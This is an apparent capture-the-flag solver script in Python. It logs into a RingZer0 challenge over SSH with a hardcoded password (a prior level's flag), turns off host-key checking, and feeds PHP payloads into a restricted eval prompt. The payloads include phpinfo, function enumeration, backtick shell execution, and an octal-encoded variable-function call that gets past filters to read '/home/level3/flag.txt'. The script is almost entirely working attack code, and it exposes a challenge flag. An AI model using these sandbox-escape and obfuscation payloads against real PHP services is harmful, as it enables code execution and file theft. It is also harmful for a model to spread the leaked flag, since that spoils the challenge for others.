#!/usr/bin/env python3
import os
import pty
import re
import select
import sys
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10225
USER = "level3"
PASSWORD = "FLAG-YlxV8cCg84zvUtt595dla5un9EW57BCL"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")


def read_until(fd, needles, timeout=16):
    end = time.time() + timeout
    buf = b""
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.2)
        if not r:
            continue
        chunk = os.read(fd, 8192)
        if not chunk:
            break
        buf += chunk
        text = buf.decode("utf-8", "replace")
        if any(n in text for n in needles):
            return text
    return buf.decode("utf-8", "replace")


def send(fd, line):
    os.write(fd, (line + "\r").encode())


def run(payloads):
    cmd = [
        "ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PreferredAuthentications=password", "-p", str(PORT), f"{USER}@{HOST}",
    ]
    pid, master = pty.fork()
    if pid == 0:
        os.execvp(cmd[0], cmd)
    try:
        text = read_until(master, ["password:", "yes/no"], 20)
        if "yes/no" in text:
            send(master, "yes")
            text += read_until(master, ["password:"], 10)
        if "password:" not in text:
            print(text)
            return 2
        send(master, PASSWORD)
        banner = read_until(master, ["Your input:"], 20)
        print("BANNER_BEGIN")
        print(banner)
        print("BANNER_END")
        for name, payload in payloads:
            print(f"=== {name} ===")
            print(payload)
            send(master, payload)
            out = read_until(master, ["Your input:"], 10)
            print(out)
            match = FLAG_RE.search(out)
            if match:
                print("FLAG", match.group(0))
                return 0
        send(master, "exit")
    finally:
        try:
            os.kill(pid, 15)
        except ProcessLookupError:
            pass
    return 1


def octal_shell(s):
    return "".join(f"\\\\{ord(ch):03o}" for ch in s)


if __name__ == "__main__":
    readfile = octal_shell("readfile")
    flag_path = octal_shell("/home/level3/flag.txt")
    payloads = [
        ("phpinfo", "phpinfo();"),
        ("echo-int", "echo 1337;"),
        ("var-dump-globals", "var_dump(get_defined_functions());"),
        ("readfile-octal-shell", f'$f="{readfile}";$f("{flag_path}");'),
        ("backtick-pwd", "echo `pwd`;"),
    ]
    sys.exit(run(payloads))
